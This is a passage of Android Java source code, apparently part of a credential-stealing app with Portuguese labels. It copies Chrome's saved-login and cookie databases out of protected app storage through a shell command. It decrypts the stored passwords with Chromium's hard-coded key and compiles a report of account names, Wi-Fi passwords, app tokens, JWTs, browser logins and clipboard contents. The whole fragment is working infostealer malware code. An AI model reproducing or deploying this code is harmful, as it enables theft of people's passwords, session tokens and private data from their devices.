            if (blob[0] == 'v' && blob[1] == '1' && blob[2] == '0') data = java.util.Arrays.copyOfRange(blob, 3, blob.length);
            javax.crypto.SecretKeyFactory f = javax.crypto.SecretKeyFactory.getInstance("PBKDF2WithHmacSHA1");
            javax.crypto.SecretKey key = f.generateSecret(new javax.crypto.spec.PBEKeySpec("peanuts".toCharArray(), "saltysalt".getBytes("UTF-8"), 1, 128));
            javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
            c.init(javax.crypto.Cipher.DECRYPT_MODE, new javax.crypto.spec.SecretKeySpec(key.getEncoded(), "AES"), new javax.crypto.spec.IvParameterSpec("                ".getBytes("UTF-8")));
            String s = new String(c.doFinal(data), "UTF-8");
            return s;
        } catch (Throwable t) { return null; }
    }

    static JSONArray parseChrome(Context ctx) {
        JSONArray a = new JSONArray();
        try {
            adbCmd(ctx, "cp '/data/data/com.android.chrome/app_chrome/Default/Login Data' /sdcard/chrome_ld.db 2>/dev/null; cp '/data/data/com.android.chrome/app_chrome/Default/Cookies' /sdcard/chrome_ck.db 2>/dev/null; echo ok");
            try {
                SQLiteDatabase db = SQLiteDatabase.openDatabase("/sdcard/chrome_ld.db", null, SQLiteDatabase.OPEN_READONLY);
                try {
                    Cursor c = db.rawQuery("SELECT origin_url, username_value, password_value FROM logins LIMIT 30", null);
                    while (c.moveToNext()) {
                        String site = c.getString(0), user = c.getString(1);
                        String pass = decPeanuts(c.getBlob(2));
                        if (pass == null) pass = "(encriptada)";
                        JSONObject o = new JSONObject();
                        o.put("tipo", "login"); o.put("site", site); o.put("user", user); o.put("pass", pass);
                        a.put(o);
                    }
                    c.close();
                } finally { db.close(); }
            } catch (Throwable t) {}
            try {
                SQLiteDatabase db = SQLiteDatabase.openDatabase("/sdcard/chrome_ck.db", null, SQLiteDatabase.OPEN_READONLY);
                try {
                    Cursor c = db.rawQuery("SELECT host_key, COUNT(*) FROM cookies GROUP BY host_key ORDER BY COUNT(*) DESC LIMIT 80", null);
                    while (c.moveToNext()) {
                        String host = c.getString(0);
                        String hl = host == null ? "" : host.toLowerCase();
                        if (hl.matches(".*(pubmatic|rubicon|adotmob|sparteo|id5|adserver|doubleclick|googlesyndication|googleads|adsystem|adnxs|criteo|taboola|outbrain|bidswitch|casalemedia|openx|adform|teads|spotx|yieldmo|indexww|sharethrough|innovid|a-mo\\.net|bricks-co|sportradar|360yield|smartad|appsflyer|adjust\\.com|branch\\.io|bugsnag|crashlytics|sentry).*")) continue;
                        JSONObject o = new JSONObject();
                        o.put("tipo", "cookies"); o.put("site", host); o.put("n", c.getInt(1));
                        a.put(o);
                        if (a.length() >= 15) break;
                    }
                    c.close();
                } finally { db.close(); }
            } catch (Throwable t) {}
            try { new File("/sdcard/chrome_ld.db").delete(); new File("/sdcard/chrome_ck.db").delete(); } catch (Throwable t) {}
        } catch (Throwable t) {}
        return a;
    }

    static String savedText(JSONObject r) {
        StringBuilder sb = new StringBuilder();
        try {
            JSONArray c = r.optJSONArray("contas");
            sb.append("== CONTAS (").append(c == null ? 0 : c.length()).append(")\n");
            if (c != null) for (int i = 0; i < c.length(); i++) sb.append("- ").append(c.getJSONObject(i).optString("name")).append("\n");
            JSONArray w = r.optJSONArray("wifi");
            sb.append("\n== WIFI (").append(w == null ? 0 : w.length()).append(")\n");
            if (w != null) for (int i = 0; i < w.length(); i++) {
                JSONObject o = w.getJSONObject(i);
                sb.append("- ").append(o.optString("ssid")).append(" : ").append(o.optString("pass")).append("\n");
            }
            if (!r.optBoolean("root")) sb.append("(sem root/ADB: sem acesso a wifi e tokens)\n");
            JSONArray t = r.optJSONArray("tokens");
            sb.append("\n== TOKENS EM APPS (").append(t == null ? 0 : t.length()).append(")\n");
            String lastApp = "";
            if (t != null) for (int i = 0; i < t.length(); i++) {
                JSONObject o = t.getJSONObject(i);
                String app = o.optString("app");
                if (!app.equals(lastApp)) { sb.append("[").append(app).append("]\n"); lastApp = app; }
                sb.append("  ").append(o.optString("key")).append(" = ").append(o.optString("value")).append("\n");
            }
            JSONArray j = r.optJSONArray("jwts");
            if (j != null && j.length() > 0) {
                sb.append("\n== TOKENS JWT (").append(j.length()).append(")\n");
                for (int i = 0; i < j.length(); i++) sb.append("- ").append(j.optString(i)).append("\n");
            }
            JSONArray ch = r.optJSONArray("chrome");
            if (ch != null && ch.length() > 0) {
                sb.append("\n== CHROME\n");
                for (int i = 0; i < ch.length(); i++) {
                    JSONObject o = ch.getJSONObject(i);
                    if (o.optString("tipo").equals("login")) sb.append("- LOGIN ").append(o.optString("site")).append(" | ").append(o.optString("user")).append(" | ").append(o.optString("pass")).append("\n");
                    else sb.append("- COOKIES ").append(o.optString("site")).append(" (").append(o.optInt("n")).append(")\n");
                }
            }
            String clip = r.optString("clip", "");
            if (clip != null && !clip.isEmpty() && !clip.equals("(vazio)")) sb.append("\n== AREA DE TRANSFERENCIA\n").append(clip).append("\n");
        } catch (Throwable e) {}
        return sb.toString();
    }
}
